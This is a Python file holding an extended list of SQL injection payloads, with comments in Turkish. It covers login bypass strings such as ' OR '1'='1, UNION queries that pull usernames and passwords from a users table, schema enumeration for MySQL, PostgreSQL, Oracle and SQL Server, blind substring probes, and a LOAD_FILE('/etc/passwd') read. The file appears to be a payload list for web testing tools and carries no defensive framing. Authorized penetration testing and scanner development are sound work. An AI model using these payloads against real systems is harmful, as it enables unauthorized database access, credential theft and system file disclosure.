# SQL Injection payload listesi (Genişletilmiş)
payloads = [
    # Temel Eşitlik Kontrolü
    "' OR '1'='1",
    "' OR 1=1 -- ",
    "' OR 1=1 #",
    "' OR 1=1/*",

    # Yorumlar ve Kapatma
    "' --",
    "' #",
    "'/*",
    "/*",
    "-- ",
    "#",

    # Hedef Belirtilmiş Kullanıcılar ve Veritabanı İşlemleri
    "admin' --",
    "admin' #",
    "admin'/*",
    "' OR 'a'='a",
    "') OR ('1'='1",
    "' OR 1=1 LIMIT 1 -- ",
    "' UNION SELECT 1,2,3,4 -- ",
    "' UNION SELECT NULL, NULL, NULL, NULL -- ",
    "' UNION SELECT username, password FROM users -- ",
    "' UNION SELECT table_name, column_name FROM information_schema.columns -- ",

    # Veritabanı Tipi ve İşlem Kontrolü
    "' OR 1=1 AND 1=1",
    "' OR 1=1 AND 2=2",
    "' OR 1=1 AND 3=3",
    "' AND 1=2 --",
    "' OR 1=1 HAVING 1=1 -- ",
    "' OR 1=1 GROUP BY NULL -- ",
    "' OR 1=1 ORDER BY 1 -- ",
    "' OR 1=1 UNION SELECT NULL, user(), NULL -- ",

    # Veritabanı İncelemesi ve Çekişmesi
    "' AND 1=1 HAVING 1=1 -- ",
    "' AND 1=2 HAVING 1=1 -- ",
    "' AND 1=1 UNION SELECT user() -- ",
    "' AND 1=1 UNION SELECT database() -- ",
    "' AND 1=1 UNION SELECT version() -- ",
    "' AND 1=1 UNION SELECT table_name FROM information_schema.tables -- ",

    # Daha Karmaşık ve Zorlu Payload'lar
    "' AND ASCII(SUBSTRING((SELECT database()), 1, 1)) > 64 -- ",
    "' AND SUBSTRING((SELECT table_name FROM information_schema.tables LIMIT 1), 1, 1) = 'a' -- ",
    "' AND (SELECT COUNT(*) FROM information_schema.tables) > 10 -- ",
    "' OR (SELECT LENGTH(password) FROM users WHERE username='admin') > 10 -- ",
    "' UNION SELECT NULL, NULL, NULL, CONCAT(username, ':', password) FROM users -- ",
    "' UNION SELECT NULL, NULL, NULL, LOAD_FILE('/etc/passwd') -- ",
    "' AND EXISTS(SELECT * FROM users WHERE username='admin') -- ",

    # SQL Enjeksiyon Başarısızlık Durumlarını Test Etmek İçin
    "' OR 'x'='y'",
    "' OR 'x'='x' -- ",
    "' OR '1'='1' AND 'x'='x'",
    "' OR 1=1 AND 'x'='x'",

    # Veritabanı Türüne Özel Payloadlar
    # MySQL
    "' AND 1=1 UNION SELECT null, table_name FROM information_schema.tables -- ",
    "' AND 1=1 UNION SELECT null, column_name FROM information_schema.columns -- ",
    "' AND 1=1 UNION SELECT null, version() -- ",

    # PostgreSQL
    "' AND 1=1 UNION SELECT null, table_name FROM pg_tables -- ",
    "' AND 1=1 UNION SELECT null, column_name FROM information_schema.columns -- ",
    "' AND 1=1 UNION SELECT null, version() -- ",

    # Oracle
    "' AND 1=1 UNION SELECT null, table_name FROM all_tables -- ",
    "' AND 1=1 UNION SELECT null, column_name FROM all_tab_columns -- ",
    "' AND 1=1 UNION SELECT null, user FROM dual -- ",

    # Microsoft SQL Server
    "' AND 1=1 UNION SELECT null, table_name FROM information_schema.tables -- ",
    "' AND 1=1 UNION SELECT null, column_name FROM information_schema.columns -- ",
    "' AND 1=1 UNION SELECT null, @@version -- "
]
